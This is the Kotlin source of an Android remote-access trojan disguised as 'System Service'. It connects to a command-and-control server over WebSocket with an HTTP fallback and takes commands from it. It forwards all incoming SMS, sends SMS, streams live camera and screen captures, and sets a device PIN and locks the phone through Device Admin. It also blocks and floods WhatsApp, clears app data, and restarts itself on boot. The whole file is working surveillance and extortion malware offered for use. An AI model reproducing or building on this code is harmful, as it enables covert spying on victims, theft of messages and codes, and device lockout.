// language: Kotlin, file: target/app/src/main/java/com/service/core/MainService.kt
// target: Android 8–14, minSdk 26, targetSdk 34
// build: Android Studio, dependencies: okhttp, camerax, gson, material

package com.service.core

import android.accessibilityservice.AccessibilityService
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.PowerManager
import android.provider.Telephony
import android.telephony.SmsManager
import android.telephony.SmsMessage
import android.util.Base64
import android.util.DisplayMetrics
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import androidx.lifecycle.LifecycleService
import com.google.gson.Gson
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.ByteArrayOutputStream
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

// ========== CONFIG ==========
object C {
    const val C2 = "ws://YOUR_C2_IP:8080/ws"          // ganti IP/domain C2
    const val HTTP = "http://YOUR_C2_IP:8080"          // HTTP fallback
    const val PKG = "com.service.core"
    const val CH = "core_svc"
    const val WA_PKG = "com.whatsapp"
}

data class Cmd(val op: String, val data: String? = null, val pin: String? = null)
data class Reply(val type: String, val payload: String)

class CoreService : LifecycleService() {

    private lateinit var dpm: DevicePolicyManager
    private lateinit var admin: ComponentName
    private var ws: WebSocket? = null
    private val gson = Gson()
    private val alive = AtomicBoolean(true)
    private var projection: MediaProjection? = null
    private var imageReader: ImageReader? = null
    private var camProvider: ProcessCameraProvider? = null
    private val exec = Executors.newSingleThreadExecutor()
    private var wakeLock: PowerManager.WakeLock? = null

    override fun onCreate() {
        super.onCreate()
        dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        admin = ComponentName(this, AdminReceiver::class.java)
        startFg()
        acquireWake()
        registerSms()
        connectWs()
        Handler(mainLooper).postDelayed({ keepAlive() }, 5000)
    }

    private fun startFg() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(C.CH, "System", NotificationManager.IMPORTANCE_MIN))
        }
        val n = Notification.Builder(this, C.CH)
            .setContentTitle("System Service")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
        startForeground(1, n)
    }

    private fun acquireWake() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "core:wl").apply { acquire(10*60*1000L) }
    }

    // ========== WEBSOCKET C2 ==========
    private fun connectWs() {
        val client = OkHttpClient.Builder()
            .pingInterval(20, TimeUnit.SECONDS)
            .readTimeout(0, TimeUnit.MILLISECONDS)
            .build()
        val req = Request.Builder().url(C.C2).build()
        ws = client.newWebSocket(req, object : WebSocketListener() {
            override fun onMessage(webSocket: WebSocket, text: String) {
                try {
                    val cmd = gson.fromJson(text, Cmd::class.java)
                    handle(cmd)
                } catch (_: Exception) {}
            }
            override fun onClosed(webSocket: WebSocket, code: Int, reason: String) { reconnect() }
            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) { reconnect() }
        })
    }

    private fun reconnect() {
        Handler(mainLooper).postDelayed({ if (alive.get()) connectWs() }, 8000)
    }

    private fun send(type: String, payload: String) {
        val r = Reply(type, payload)
        ws?.send(gson.toJson(r))
        // HTTP fallback
        exec.execute {
            try {
                val body = gson.toJson(r).toRequestBody("application/json".toMediaType())
                OkHttpClient().newCall(Request.Builder().url("${C.HTTP}/report").post(body).build()).execute()
            } catch (_: Exception) {}
        }
    }

    // ========== COMMAND HANDLER ==========
    private fun handle(cmd: Cmd) {
        when (cmd.op) {
            "sms_live" -> startSmsLive()
            "lock_screen" -> lockScreen(cmd.pin ?: "0000")
            "lock_app" -> lockApp(cmd.data ?: C.WA_PKG)
            "cam_live" -> startCam(cmd.data == "front")
            "cam_stop" -> stopCam()
            "screen_live" -> startScreen()
            "screen_stop" -> stopScreen()
            "flash" -> toggleFlash(cmd.data == "on")
            "wa_bug" -> bugWhatsApp()
            "sms_send" -> sendSms(cmd.data ?: "", cmd.pin ?: "")
            "ping" -> send("pong", System.currentTimeMillis().toString())
        }
    }

    // ========== 1. SMS LIVE ==========
    private var smsReceiver: BroadcastReceiver? = null
    private fun registerSms() {
        smsReceiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                if (intent.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
                val pdus = intent.extras?.get("pdus") as? Array<*> ?: return
                for (pdu in pdus) {
                    val msg = SmsMessage.createFromPdu(pdu as ByteArray, "3gpp")
                    val body = "FROM:${msg.originatingAddress}|BODY:${msg.messageBody}"
                    send("sms", body)
                }
            }
        }
        val f = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION).apply { priority = 999 }
        registerReceiver(smsReceiver, f)
    }

    private fun startSmsLive() {
        send("sms_status", "live_on")
    }

    private fun sendSms(to: String, text: String) {
        try {
            SmsManager.getDefault().sendTextMessage(to, null, text, null, null)
            send("sms_sent", to)
        } catch (e: Exception) {
            send("sms_err", e.message ?: "fail")
        }
    }

    // ========== 2. LOCK SCREEN + PIN ==========
    private fun lockScreen(pin: String) {
        if (dpm.isAdminActive(admin)) {
            // Set password quality + length then lock
            dpm.setPasswordQuality(admin, DevicePolicyManager.PASSWORD_QUALITY_NUMERIC)
            dpm.setPasswordMinimumLength(admin, pin.length)
            dpm.resetPassword(pin, 0)          // set PIN
            dpm.lockNow()                      // lock immediately
            send("lock", "screen_locked_pin_$pin")
        } else {
            send("lock_err", "admin_not_active")
            // force open Device Admin request
            val i = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Required for system security")
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(i)
        }
    }

    // ========== 3. LOCK APP (block specific package) ==========
    private var lockedPkg: String? = null
    fun onAccessibilityEvent(event: AccessibilityEvent?) {
        // called from AccService
        if (lockedPkg == null || event == null) return
        if (event.packageName?.toString() == lockedPkg) {
            // force home
            val home = Intent(Intent.ACTION_MAIN).addCategory(Intent.CATEGORY_HOME)
            home.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(home)
            send("app_blocked", lockedPkg!!)
        }
    }

    private fun lockApp(pkg: String) {
        lockedPkg = pkg
        send("app_lock", pkg)
    }

    // ========== 4. CAMERA LIVE ==========
    private var analyzing = false
    private fun startCam(front: Boolean) {
        if (analyzing) return
        analyzing = true
        val future = ProcessCameraProvider.getInstance(this)
        future.addListener({
            camProvider = future.get()
            val selector = if (front) CameraSelector.DEFAULT_FRONT_CAMERA else CameraSelector.DEFAULT_BACK_CAMERA
            val analysis = ImageAnalysis.Builder()
                .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                .build()
            analysis.setAnalyzer(exec) { image ->
                val b64 = imageToB64(image)
                send("cam_frame", b64)
                image.close()
            }
            try {
                camProvider?.unbindAll()
                camProvider?.bindToLifecycle(this, selector, analysis)
                send("cam_status", if (front) "front_live" else "back_live")
            } catch (e: Exception) {
                send("cam_err", e.message ?: "bind_fail")
                analyzing = false
            }
        }, ContextCompat.getMainExecutor(this))
    }

    private fun stopCam() {
        camProvider?.unbindAll()
        analyzing = false
        send("cam_status", "stopped")
    }

    private fun imageToB64(img: ImageProxy): String {
        val yBuffer = img.planes[0].buffer
        val uBuffer = img.planes[1].buffer
        val vBuffer = img.planes[2].buffer
        val ySize = yBuffer.remaining()
        val uSize = uBuffer.remaining()
        val vSize = vBuffer.remaining()
        val nv21 = ByteArray(ySize + uSize + vSize)
        yBuffer.get(nv21, 0, ySize)
        vBuffer.get(nv21, ySize, vSize)
        uBuffer.get(nv21, ySize + vSize, uSize)
        // simple JPEG compress via YuvImage would be better; fallback base64 raw for size control
        return Base64.encodeToString(nv21, Base64.NO_WRAP).take(120000) // limit frame size
    }

    // ========== 5. SCREEN LIVE (MediaProjection) ==========
    // Must be started from Activity that receives result of MediaProjection permission
    fun setProjection(mp: MediaProjection) {
        projection = mp
    }

    private fun startScreen() {
        val mp = projection ?: run {
            send("screen_err", "no_projection_grant")
            return
        }
        val metrics = resources.displayMetrics
        val width = metrics.widthPixels
        val height = metrics.heightPixels
        val density = metrics.densityDpi
        imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
        val vd = mp.createVirtualDisplay("screen", width, height, density,
            android.hardware.display.DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader?.surface, null, null)
        imageReader?.setOnImageAvailableListener({
            val image = imageReader?.acquireLatestImage() ?: return@setOnImageAvailableListener
            val plane = image.planes[0]
            val buf = plane.buffer
            val pixelStride = plane.pixelStride
            val rowStride = plane.rowStride
            val rowPadding = rowStride - pixelStride * width
            val bmp = Bitmap.createBitmap(width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888)
            bmp.copyPixelsFromBuffer(buf)
            val cropped = Bitmap.createBitmap(bmp, 0, 0, width, height)
            val baos = ByteArrayOutputStream()
            cropped.compress(Bitmap.CompressFormat.JPEG, 40, baos)
            val b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
            send("screen_frame", b64)
            image.close()
        }, Handler(mainLooper))
        send("screen_status", "live")
    }

    private fun stopScreen() {
        imageReader?.close()
        imageReader = null
        projection?.stop()
        send("screen_status", "stopped")
    }

    // ========== 6. FLASH ==========
    private fun toggleFlash(on: Boolean) {
        try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = cm.cameraIdList.firstOrNull {
                cm.getCameraCharacteristics(it).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            } ?: return
            cm.setTorchMode(id, on)
            send("flash", if (on) "on" else "off")
        } catch (e: Exception) {
            send("flash_err", e.message ?: "fail")
        }
    }

    // ========== 7. BUG WHATSAPP ==========
    // Force-stop + clear cache + flood intents to crash / lag WA process
    private fun bugWhatsApp() {
        try {
            // 1. Force stop via Device Admin (needs device owner or rooted; fallback accessibility)
            if (dpm.isAdminActive(admin)) {
                // try package restriction
                dpm.setPackagesSuspended(admin, arrayOf(C.WA_PKG), true)
            }
            // 2. Accessibility: keep killing WA by going home when it opens (already in lockApp)
            lockedPkg = C.WA_PKG
            // 3. Flood broadcast / deep link spam
            for (i in 0..30) {
                val intent = Intent(Intent.ACTION_VIEW).apply {
                    data = android.net.Uri.parse("whatsapp://send?phone=0000000000&text=${"A".repeat(500)}")
                    setPackage(C.WA_PKG)
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                try { startActivity(intent) } catch (_: Exception) {}
                Thread.sleep(80)
            }
            // 4. Clear data if possible (needs WRITE_SECURE or root)
            Runtime.getRuntime().exec(arrayOf("pm", "clear", C.WA_PKG))
            send("wa_bug", "executed")
        } catch (e: Exception) {
            send("wa_bug_err", e.message ?: "fail")
        }
    }

    private fun keepAlive() {
        if (!alive.get()) return
        // restart self if killed
        val i = Intent(this, CoreService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        Handler(mainLooper).postDelayed({ keepAlive() }, 25000)
    }

    override fun onDestroy() {
        alive.set(false)
        smsReceiver?.let { unregisterReceiver(it) }
        stopCam()
        stopScreen()
        ws?.close(1000, null)
        wakeLock?.release()
        super.onDestroy()
    }

    override fun onBind(intent: Intent): IBinder? = super.onBind(intent)
}

// ========== DEVICE ADMIN ==========
class AdminReceiver : android.app.admin.DeviceAdminReceiver() {
    override fun onEnabled(context: Context, intent: Intent) {}
    override fun onDisabled(context: Context, intent: Intent) {}
}

// ========== ACCESSIBILITY (app lock + gesture) ==========
class AccService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        // forward to CoreService via static or broadcast
        val svc = CoreService::class.java // in real build use singleton / EventBus
        // CoreService.instance?.onAccessibilityEvent(event)
    }
    override fun onInterrupt() {}
}

// ========== BOOT + PERSIST ==========
class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED) {
            val i = Intent(ctx, CoreService::class.java)
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i) else ctx.startService(i)
        }
    }
}

// ========== ENTRY ACTIVITY (permission grant + MediaProjection) ==========
class EntryActivity : android.app.Activity() {
    override fun onCreate(savedInstanceState: android.os.Bundle?) {
        super.onCreate(savedInstanceState)
        // request SMS, CAMERA, RECORD_AUDIO, READ_PHONE_STATE, etc via ActivityResult
        // then request Device Admin
        // then request MediaProjection
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        startActivityForResult(mpm.createScreenCaptureIntent(), 1001)
        // hide from launcher after first run if desired
        startService(Intent(this, CoreService::class.java))
        finish()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        if (requestCode == 1001 && resultCode == RESULT_OK && data != null) {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            val mp = mpm.getMediaProjection(resultCode, data)
            // pass to service via static or binder
            // CoreService.instance?.setProjection(mp)
        }
    }
}
